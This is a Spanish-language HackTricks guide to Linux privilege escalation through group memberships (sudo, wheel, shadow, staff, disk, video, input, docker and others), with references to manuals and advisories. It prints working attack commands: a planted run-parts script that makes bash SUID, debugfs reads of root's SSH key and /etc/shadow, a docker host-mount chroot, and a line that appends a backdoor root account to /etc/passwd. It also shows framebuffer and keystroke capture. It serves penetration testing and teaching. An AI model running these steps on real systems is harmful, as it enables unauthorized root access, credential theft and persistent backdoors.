# <span class="translation-source-anchor" id="interesting-groups---linux-privesc"></span>Grupos interesantes - Escalada de privilegios en Linux

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sudoadmin-groups"></span>Grupos sudo/administración

### <span class="translation-source-anchor" id="pe---method-1"></span>**PE - Método 1**

**A veces**, la política de **/etc/sudoers** de un sistema (o un archivo incluido desde ella) contiene entradas como estas:<sup>[[3]](#references)</sup>

```bash
# Allow members of group sudo to execute any command
%sudo	ALL=(ALL:ALL) ALL

# Allow members of group admin to execute any command
%admin 	ALL=(ALL:ALL) ALL
```

Esto significa que cualquier usuario que coincida con cualquiera de las entradas puede ejecutar cualquier comando como cualquier usuario de destino mediante `sudo` (sujeto al resto de la política).<sup>[[3]](#references)</sup>

Si este es el caso, para **convertirte en root, solo tienes que ejecutar**:

```
sudo su
```

Si `sudo -l` permite una ejecución restringida de `adduser` con solo un nombre de usuario, comprueba si crea un grupo primario con el mismo nombre que aún no exista. Una cuenta nueva en ese grupo puede obtener privilegios si la política sudoers efectiva ya se los concede a `%group`; comprueba tanto el comportamiento de creación del grupo como la regla del grupo antes de considerar esto una vía de escalada. Crear una cuenta modifica el sistema, así que inspecciona primero la política.

### <span class="translation-source-anchor" id="pe---method-2"></span>PE - Método 2

Busca todos los binarios SUID y comprueba si existe el binario **Pkexec**:

```bash
find / -perm -4000 2>/dev/null
```

Si **pkexec es un binario SUID**, puede ejecutar un programa como otro usuario solo cuando polkit autoriza la acción solicitada; el bit SUID por sí solo no garantiza acceso root. Comprueba la política instalada y la autorización de la sesión de destino, en lugar de suponer que pertenecer a **sudo** o **admin** es suficiente.<sup>[[4]](#references)[[5]](#references)</sup>

Para la vía independiente [CVE-2021-4034](https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt), verifica primero que `pkexec` sea un archivo ejecutable **propiedad de root y con SUID** . Un binario instalado sin ese bit no es la escalada local mediante SUID descrita en el aviso. Una cadena de versión del proyecto original es solo una pista: las distribuciones pueden [integrar la corrección en versiones anteriores del paquete](https://ubuntu.com/security/CVE-2021-4034), así que comprueba el paquete del proveedor instalado y las mitigaciones antes de considerarlo vulnerable.

[CVE-2021-3560](https://securitylab.github.com/advisories/GHSL-2021-074-polkit/) es una vía distinta de polkit: una condición de carrera en la autorización de D-Bus, no un fallo SUID de `pkexec`. Revisa el paquete polkit del proveedor instalado y comprueba si una acción D-Bus privilegiada accesible puede realizar un cambio útil; una vía de creación de cuentas también requiere un servicio adecuado, como AccountsService, y el acceso sudo de cualquier grupo nuevo depende de la política sudo efectiva. Una versión de polkit o un servicio instalado que se haya reportado solo son indicios para investigar, especialmente cuando los proveedores [integran correcciones](https://access.redhat.com/security/cve/cve-2021-3560). La enumeración pasiva no debe activar la condición de carrera.

En las distribuciones que todavía usan el antiguo backend Local Authority, inspecciona sus reglas de grupo con:

```bash
cat /etc/polkit-1/localauthority.conf.d/*
```

Los nombres de grupo pertinentes y los valores predeterminados varían según la distribución; un grupo solo es útil en este caso si la política local lo menciona.<sup>[[5]](#references)</sup>

Para **convertirte en root, puedes ejecutar**:

```bash
pkexec "/bin/sh" #Authentication is required according to the local policy
```

Si intentas ejecutar **pkexec** y obtienes este **error**:

```bash
polkit-agent-helper-1: error response to PolicyKit daemon: GDBus.Error:org.freedesktop.PolicyKit1.Error.Failed: No session for cookie
==== AUTHENTICATION FAILED ===
Error executing command as another user: Not authorized
```

En una sesión SSH sin un agente de autenticación registrado, `pkexec` puede fallar con este error incluso cuando la política permitiría la acción; polkit documenta `pkttyagent` como un agente de autenticación de texto para sesiones que no son de escritorio. El comportamiento exacto depende de la versión y la distribución, así que verifica la política local y la configuración del agente. Una solución alternativa descrita para algunas versiones afectadas de NixOS usa **2 sesiones SSH distintas**.<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

Una ACL que deniega a una cuenta el acceso a `su` rige ese ejecutable, no todas las vías para realizar una acción autorizada por un administrador. Si las credenciales de un administrador se exponen de forma independiente, revisa si la política efectiva de polkit permite una acción distinta, como iniciar un servicio transitorio del sistema mediante `systemd-run`, qué identidad acepta el agente de autenticación y qué identidad usaría el servicio resultante. [Polkit distingue entre autenticarse como propietario de la sesión y como administrador](https://polkit.pages.freedesktop.org/polkit/polkit.8.html), mientras que [systemd-run puede solicitar un servicio transitorio al gestor del sistema](https://systemd.io/CONTROL_GROUP_INTERFACE/). Una entrada en el historial, un comando instalado o un archivo de políticas legible no demuestran por sí solos que exista autorización ni que las credenciales sean válidas; una revisión pasiva no debe enviar credenciales ni iniciar una unidad.

```bash:session1
echo $$ #Step1: Get current PID
pkexec "/bin/bash" #Step 3, execute pkexec
#Step 5, if correctly authenticate, you will have a root session
```

```bash:session2
pkttyagent --process <PID of session1> #Step 2, attach pkttyagent to session1
#Step 4, you will be asked in this session to authenticate to pkexec
```

## <span class="translation-source-anchor" id="wheel-group"></span>Grupo wheel

A veces, una política de sudoers también puede contener esta entrada:

```
%wheel	ALL=(ALL:ALL) ALL
```

Esto significa que cualquier usuario al que se aplique esta entrada puede ejecutar cualquier comando como cualquier usuario de destino mediante `sudo` (sujeto al resto de la política).<sup>[[3]](#references)</sup>

Si este es el caso, para **convertirte en root, basta con ejecutar**:

```
sudo su
```

## <span class="translation-source-anchor" id="shadow-group"></span>Grupo shadow

En los sistemas cuyos permisos lo permiten, los usuarios del grupo **shadow** pueden **leer** **/etc/shadow**; comprueba los permisos y las ACL reales en el sistema objetivo:<sup>[[6]](#references)[[7]](#references)</sup>

```
-rw-r----- 1 root shadow 1824 Apr 26 19:10 /etc/shadow
```

Así que lee el archivo e intenta **descifrar algunos hashes**.

Una breve aclaración sobre el estado de bloqueo al analizar hashes:
- Las entradas con `!` o `*` suelen impedir el inicio de sesión interactivo con contraseña.
- `!hash` significa que la contraseña estaba bloqueada; los caracteres restantes representan el campo de contraseña anterior al bloqueo.
- Un campo que contiene `*` no es un hash `crypt(3)` válido e impide el inicio de sesión con contraseña de UNIX; no deduzcas de ello si se había establecido una contraseña.
Esto resulta útil para clasificar cuentas aunque no se pueda iniciar sesión directamente.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="staff-group"></span>Grupo staff

**staff**: Permite a los usuarios añadir modificaciones locales al sistema (`/usr/local`) sin necesitar privilegios de root (ten en cuenta que los ejecutables de `/usr/local/bin` están en la variable PATH de cualquier usuario y pueden «reemplazar» los ejecutables de `/bin` y `/usr/bin` que tengan el mismo nombre). Compáralo con el grupo «adm», más relacionado con la supervisión y la seguridad.<sup>[[2]](#references)[[7]](#references)</sup>

En las configuraciones de Debian donde `/usr/local/bin` precede a `/usr/bin` en `PATH` (como en los ejemplos siguientes), un comando sin ruta explícita se resuelve primero como la copia de `/usr/local/bin`; confirma el valor efectivo de `PATH` en el sistema objetivo.

```bash
$ echo $PATH
/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games

# echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

Si un proceso con privilegios resuelve un comando sin ruta explícita mediante un `/usr/local/bin` en el que se puede escribir, reemplazar ese comando puede hacer que se ejecute con los privilegios del proceso; confirma la ruta real y el desencadenante antes de probarlo.

En los sistemas Ubuntu, `pam_motd` ejecuta como root, al iniciar sesión, scripts ejecutables mediante `run-parts --lsbsysinit`; los trabajos de cron también pueden usar `run-parts`, pero esto depende de la distribución y la configuración.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
$ cat /etc/crontab | grep run-parts
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
```

En un nuevo inicio de sesión SSH, `pspy` puede ayudar a confirmar si esta ruta se invoca realmente en el objetivo; puede observar las líneas de comandos de los procesos sin permisos de root.<sup>[[10]](#references)[[12]](#references)</sup>

```bash
$ pspy64
2024/02/01 22:02:08 CMD: UID=0     PID=1      | init [2]
2024/02/01 22:02:10 CMD: UID=0     PID=17883  | sshd: [accepted]
2024/02/01 22:02:10 CMD: UID=0     PID=17884  | sshd: [accepted]
2024/02/01 22:02:14 CMD: UID=0     PID=17886  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17887  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17888  | run-parts --lsbsysinit /etc/update-motd.d
2024/02/01 22:02:14 CMD: UID=0     PID=17889  | uname -rnsom
2024/02/01 22:02:14 CMD: UID=0     PID=17890  | sshd: mane [priv]
2024/02/01 22:02:15 CMD: UID=0     PID=17891  | -bash
```

**Explotación**

```bash
# 0x1 Add a run-parts script in /usr/local/bin/
$ vi /usr/local/bin/run-parts
#! /bin/bash
chmod 4777 /bin/bash

# 0x2 Don't forget to add a execute permission
$ chmod +x /usr/local/bin/run-parts

# 0x3 start a new ssh sesstion to trigger the run-parts program

# 0x4 check premission for `u+s`
$ ls -la /bin/bash
-rwsrwxrwx 1 root root 1099016 May 15  2017 /bin/bash

# 0x5 root it
$ /bin/bash -p
```

## <span class="translation-source-anchor" id="disk-group"></span>Grupo disk

La pertenencia al grupo **disk** puede otorgar acceso directo a los dispositivos de bloques y a menudo está **cerca de conceder acceso root**; Debian lo describe como prácticamente equivalente a root, pero verifica los permisos reales de los dispositivos y la disposición del almacenamiento en el objetivo.<sup>[[7]](#references)</sup>

Entre las rutas habituales de dispositivos se incluyen `/dev/sd*`, pero NVMe y otras disposiciones de almacenamiento usan nombres distintos.

```bash
df -h #Find where "/" is mounted
debugfs /dev/sda1
debugfs: cd /root
debugfs: ls
debugfs: cat /root/.ssh/id_rsa
debugfs: cat /etc/shadow
```

`debugfs` funciona con sistemas de archivos ext2/ext3/ext4; rutas como `/root` y `/etc/shadow` mencionadas arriba son archivos dentro del sistema de archivos abierto, mientras que el segundo argumento de `dump` es una ruta de salida en el sistema de archivos nativo.<sup>[[8]](#references)</sup> Por ejemplo, esto extrae `/tmp/asd1.txt` del sistema de archivos abierto a `/tmp/asd2.txt` en el sistema de archivos nativo:

```bash
debugfs /dev/sda1
debugfs:  dump /tmp/asd1.txt /tmp/asd2.txt
```

La opción `-w` abre el sistema de archivos con permisos de lectura y escritura, y el comando `write` copia un archivo nativo al sistema de archivos abierto. Evita usarlo en un sistema de archivos activo y montado, porque las modificaciones directas pueden dañarlo; si es posible, trabaja con una imagen sin conexión.<sup>[[8]](#references)</sup>

```bash
debugfs -w /dev/sda1
debugfs:  write /tmp/asd1.txt /tmp/asd2.txt
```

## <span class="translation-source-anchor" id="video-group"></span>Grupo video

Con el comando `w` puedes averiguar **quién ha iniciado sesión en el sistema** y mostrará un resultado como el siguiente.<sup>[[20]](#references)</sup>

```bash
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
yossi    tty1                      22:16    5:13m  0.05s  0.04s -bash
moshe    pts/1    10.10.14.44      02:53   24:07   0.06s  0.06s /bin/bash
```

La entrada **tty1** identifica la primera consola virtual de Linux; por sí sola no demuestra que haya un usuario físicamente presente en el equipo, especialmente en contenedores u otros entornos.<sup>[[21]](#references)</sup>

En los sistemas que exponen un dispositivo de búfer de fotogramas legible, la pertenencia al grupo **video** puede otorgar acceso a ese dispositivo. La interfaz de búfer de fotogramas de Linux documenta `/dev/fb0` como un dispositivo de memoria legible que se puede copiar para obtener una captura de pantalla; la ruta `/sys/class/graphics/fb0/virtual_size` solo está disponible cuando existe ese atributo de fbdev en sysfs, así que primero comprueba el objetivo.<sup>[[7]](#references)[[9]](#references)</sup>

```bash
cat /dev/fb0 > /tmp/screen.raw
cat /sys/class/graphics/fb0/virtual_size
```

Si la versión instalada de **GIMP** permite importar datos sin procesar, abre **`screen.raw`** con esa herramienta de importación; la compatibilidad y los controles varían según la versión y el complemento.<sup>[[22]](#references)</sup>

![Grupo disk - Grupo video: Para abrir la imagen sin procesar, puedes usar GIMP; selecciona el archivo screen.raw y elige Datos de imagen sin procesar como tipo de archivo](<../../../images/image (463).png>)

Configura el ancho y el alto de la imagen para que coincidan con la geometría del búfer de fotogramas; prueba los formatos de píxel y tipos de imagen disponibles hasta que el resultado sea legible.<sup>[[9]](#references)</sup>

![Grupo disk - Grupo video: Luego cambia el ancho y el alto por los que se usan en la pantalla y prueba distintos tipos de imagen (y selecciona el que muestre mejor la pantalla)](<../../../images/image (317).png>)

## <span class="translation-source-anchor" id="input-group"></span>Grupo input

En los sistemas que conceden al grupo `input` acceso de lectura a los dispositivos de eventos del teclado, un miembro puede observar las pulsaciones de teclas sin procesar de ese dispositivo. Comprueba primero el modo y la ACL reales: una sesión local activa puede recibir acceso mediante una ACL `uaccess`, y el nombre del grupo por sí solo no garantiza el acceso.<sup>[[23]](#references)[[24]](#references)</sup>

Busca el controlador `eventX` del teclado, confirma que la cuenta actual pueda leer su nodo y luego supervisa una prueba breve autorizada con `evtest`. **No** uses `--grab`: toma el acceso exclusivo y puede impedir que otras aplicaciones reciban la entrada.<sup>[[25]](#references)[[26]](#references)</sup>

```bash
id -nG
cat /proc/bus/input/devices            # Match the keyboard name with its eventX handler
ls -l /dev/input/by-id/*event-kbd      # If persistent keyboard links exist
getfacl /dev/input/eventX             # Check effective group/seat ACL access
evtest /dev/input/eventX              # Stop with Ctrl-C after the test
```

`EV_KEY` informa códigos de teclas, no texto ya formado: el valor `1` indica una pulsación, `0` una liberación y `2` una repetición. Esto puede revelar las teclas que se escriben en otra sesión con ese teclado físico, incluidas las credenciales, pero no concede por sí mismo acceso root. Un compositor de escritorio no revoca el acceso al nodo de dispositivo sin procesar.<sup>[[25]](#references)</sup>

Para consultar las comprobaciones más amplias de identidad y sesión, consulta [usuarios y sesiones](../user-and-session-triage.md).

## <span class="translation-source-anchor" id="root-group"></span>Grupo root

Pertenecer al grupo **root** no otorga el UID de root, pero los archivos con permisos de escritura para el grupo y propiedad de `root` pueden ser relevantes si los utilizan servicios o bibliotecas con privilegios. Comprueba los permisos reales del archivo y cómo se utiliza antes de considerarlo una vía para escalar privilegios.

**Comprueba qué archivos pueden modificar los miembros de root**:

```bash
find / -group root -perm -g=w 2>/dev/null
```

## <span class="translation-source-anchor" id="docker-group"></span>Grupo docker

Pertenecer al grupo `docker` otorga acceso de nivel root al daemon de Docker en las instalaciones estándar con privilegios de root. Como los montajes bind son de lectura y escritura de forma predeterminada, un usuario que pueda controlar ese daemon puede montar el `/` del host en un contenedor y modificar archivos del host; esto equivale a obtener acceso root en el host.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

La pertenencia a grupos puede no estar sincronizada entre `/etc/group`, `/etc/gshadow` y el token del proceso actual. Si un usuario no aparece en `id -nG` pero `newgrp docker` funciona, comprueba qué grupo muestra `id` en la nueva shell y verifica si el socket de Docker realmente permite escritura y sirve a un daemon con privilegios de root. El nombre del grupo por sí solo no demuestra que se tenga control del host. Limita cualquier sondeo automatizado de `newgrp` para evitar que una solicitud de contraseña bloquee la enumeración.

```bash
docker image #Get images from the docker service

#Get a shell inside a docker container with access as root to the filesystem
docker run -it --rm -v /:/mnt <imagename> chroot /mnt bash
#If you want full access from the host, create a backdoor in the passwd file
echo 'toor:$1$.ZcF5ts0$i4k6rQYzeegUkacRCvfxC0:0:0:root:/root:/bin/sh' >> /etc/passwd

#Ifyou just want filesystem and network access you can startthe following container:
docker run --rm -it --pid=host --net=host --privileged -v /:/mnt <imagename> chroot /mnt bash
```

Por último, si no te convence ninguna de las sugerencias anteriores o no funcionan por algún motivo (¿un cortafuegos de la API de Docker?), siempre puedes intentar **ejecutar un contenedor con privilegios y escapar de él** , como se explica aquí:

{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

Si tienes permisos de escritura en el socket de Docker, lee [**esta publicación sobre cómo escalar privilegios aprovechando el socket de Docker**](../../linux-basics/linux-privilege-escalation/index.html#writable-docker-socket).

{{#ref}}
https://github.com/KrustyHack/docker-privilege-escalation
{{#endref}}

{{#ref}}
https://fosterelli.co/privilege-escalation-via-docker.html
{{#endref}}

## <span class="translation-source-anchor" id="lxclxd-group"></span>Grupo lxc/lxd

{{#ref}}
lxd-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="adm-group"></span>Grupo adm

Por lo general, los **miembros** del grupo **`adm`** tienen permiso para **leer archivos de registro** ubicados en _/var/log/_.\
Por lo tanto, si has comprometido a un usuario de este grupo, deberías sin duda **echar un vistazo a los registros**.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="backup--operator--lp--mail-groups"></span>Grupos backup / operator / lp / mail

Estos grupos tienen significados específicos según el servicio y la distribución. Debian documenta `backup` para las tareas delegadas de copia de seguridad y restauración, `lp` para los servicios de impresión y `mail` para `/var/mail`; por eso, comprueba los permisos locales antes de considerar que pertenecer a estos grupos es una vía para escalar privilegios.<sup>[[7]](#references)</sup>

A menudo son vectores de **descubrimiento de credenciales** , más que vías directas para obtener acceso root:
- **backup**: puede exponer archivos de copia de seguridad con configuraciones, claves, volcados de bases de datos o tokens.
- **operator**: acceso operativo específico de la plataforma que puede filtrar datos confidenciales de ejecución.
- **lp**: las colas o áreas de almacenamiento de impresión pueden contener el contenido de documentos.
- **mail**: los buzones pueden exponer enlaces de restablecimiento, códigos OTP y credenciales internas.

Considera la pertenencia a este grupo como un hallazgo de exposición de datos de alto impacto e investiga la reutilización de contraseñas y tokens.

## <span class="translation-source-anchor" id="auth-group"></span>Grupo auth

En OpenBSD, cuando S/Key está configurado, `/etc/skey` pertenece a `root:auth` y el acceso a sus registros requiere pertenecer al grupo `auth`; Los registros de YubiKey se almacenan en `/var/db/yubikey`.<sup>[[16]](#references)[[17]](#references)</sup> Una configuración vulnerable de OpenBSD 6.6 con S/Key o YubiKey habilitado permitía a los usuarios locales con privilegios de `auth` convertirse en root; Qualys documenta el requisito previo y la cadena de explotación, y la PoC enlazada la implementa.<sup>[[18]](#references)[[19]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Autenticación de pkexec/pkttyagent sin una sesión gráfica (problema n.º 18012 de NixOS)](https://github.com/NixOS/nixpkgs/issues/18012#issuecomment-335350903)
- [2] [Grupos del sistema - Wiki de Debian](https://wiki.debian.org/SystemGroups)
- [3] [sudoers(5) — sudo — páginas de manual de Debian](https://manpages.debian.org/bookworm/sudo/sudoers.5.en.html)
- [4] [pkexec — Manual de referencia de polkit](https://polkit.pages.freedesktop.org/polkit/pkexec.1.html)
- [5] [polkit — Manual de referencia de polkit](https://polkit.pages.freedesktop.org/polkit/polkit.8.html)
- [6] [shadow(5) — página del manual de Linux](https://man7.org/linux/man-pages/man5/shadow.5.html)
- [7] [Manual de seguridad de Debian](https://www.debian.org/doc/manuals/securing-debian-manual/securing-debian-manual.en.pdf)
- [8] [debugfs(8) — página del manual de Linux](https://www.man7.org/linux/man-pages/man8/debugfs.8.html)
- [9] [El dispositivo de búfer de fotogramas — documentación del kernel de Linux](https://docs.kernel.org/fb/framebuffer.html)
- [10] [update-motd(5) — páginas de manual de Ubuntu](https://manpages.ubuntu.com/manpages/resolute/man5/update-motd.5.html)
- [11] [run-parts(8) — páginas de manual de Debian](https://manpages.debian.org/unstable/debianutils/run-parts.8.en.html)
- [12] [pspy — supervisión de procesos de Linux sin privilegios](https://github.com/DominicBreuker/pspy)
- [13] [Docker Engine security](https://docs.docker.com/engine/security/)
- [14] [Administrar Docker como usuario no root](https://docs.docker.com/engine/install/linux-postinstall)
- [15] [Ejecución de contenedores — documentación de Docker](https://docs.docker.com/engine/containers/run/)
- [16] [skey(5) — páginas de manual de OpenBSD](https://man.openbsd.org/skey.5)
- [17] [login_yubikey(8) — páginas de manual de OpenBSD](https://man.openbsd.org/login_yubikey.8)
- [18] [Vulnerabilidades de autenticación en OpenBSD — aviso de seguridad de Qualys](https://www.openwall.com/lists/oss-security/2019/12/04/5)
- [19] [openbsd-authroot — PoC de explotación local](https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-19520/openbsd-authroot)
- [20] [w(1) — página del manual de Linux](https://man7.org/linux/man-pages/man1/w.1.html)
- [21] [Dispositivos asignados por Linux (versión 4.x o posterior)](https://docs.kernel.org/6.16/admin-guide/devices.html)
- [22] [Importación y exportación de imágenes — Documentación de GIMP](https://docs.gimp.org/3.0/en/gimp-prefs-import-export.html)
- [23] [Orientación sobre los permisos del dispositivo beep — Fuentes de Debian](https://sources.debian.org/src/beep/1.4.9-1/PERMISSIONS.md)
- [24] [sd-login — manual de systemd](https://freedesktop.org/software/systemd/man/latest/sd-login.html)
- [25] [Códigos de eventos de entrada — documentación del kernel de Linux](https://docs.kernel.org/5.18/input/event-codes.html)
- [26] [evtest(1) — páginas del manual de Debian](https://manpages.debian.org/bookworm/evtest/evtest.1.en.html)
{{#include ../../../banners/hacktricks-training.md}}
